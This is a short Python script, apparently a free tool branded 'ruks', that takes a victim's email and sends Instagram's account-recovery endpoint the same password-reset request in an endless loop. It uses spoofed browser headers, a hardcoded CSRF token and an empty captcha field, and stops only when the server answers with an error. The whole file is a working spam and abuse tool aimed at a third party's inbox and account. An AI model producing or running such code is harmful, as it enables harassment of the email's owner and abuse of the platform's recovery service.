import requests
E = '\033[1;31m'
A = '\033[1;33m'
Q = '\033[1;34m'
G = '\033[1;32m'
W = '\033[1;33m'
g ='='*60
print(f"""{G}{g}                      
	                    $$\                 
	                    $$ |                
	 $$$$$$\  $$\   $$\ $$ |  $$\  $$$$$$$\ 
{E}	$$  __$$\ $$ |  $$ |$$ | $$  |$$  _____|
{A}	$$ |  \__|$$ |  $$ |$$$$$$  / \$$$$$$\  
{A}	$$ |      $$ |  $$ |$$  _$$<   \____$$\ 
{E}	$$ |      \$$$$$$  |$$ | \$$\ $$$$$$$  |
{G}	\__|       \______/ \__|  \__|\_______/ 

 The tool is completely free and from the developer of ruks
{g}""")
ruks1 =input(E+'['+A+'+'+E+']'+A+' Email :'+G)
url = "https://www.instagram.com/accounts/account_recovery_send_ajax/"
headers = {
	        "accept": "*/*",
	        "accept-encoding": "gzip,deflate,br",
	        "accept-language": "ar,en-US;q=0.9,en;q=0.8",
	        "content-length": "49",
	        "content-type": "application/x-www-form-urlencoded",
	        "origin": "https://www.instagram.com",
	        "referer": "https://www.instagram.com/accounts/password/reset/",
	        "user-agent": "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.83 Safari/537.36",
	        "x-csrftoken": "j4u26vxxC6D7eE63HhBde0ahZeN4mVfK",
	        "x-ig-app-id": "936619743392459"
	    }
	    
data = {"email_or_username":ruks1, "recaptcha_challenge_field": ""}
RUKS =0
if(not  '@' in ruks1 ):
	print(f'{E}Please enter an {A}"email"{E} only{Q}')
	exit(0)
while True:
	try:
		RUKS+=1
		ruks = requests.post(url, headers=headers, data=data)
		
		if ruks.status_code == 200:
			print(f'{G}REST number {A}-{RUKS}-{G} has been connected')	
		elif ruks.status_code == 400:			
			print(f'{E}The process is completed {A}[GOOD]')
			break
		else:
			print(f'{E}The process is completed {A}[Bad]')
			break
	except:
		print(f'{W}There is an {E}error{W} in the process')
		break     	  	       	    
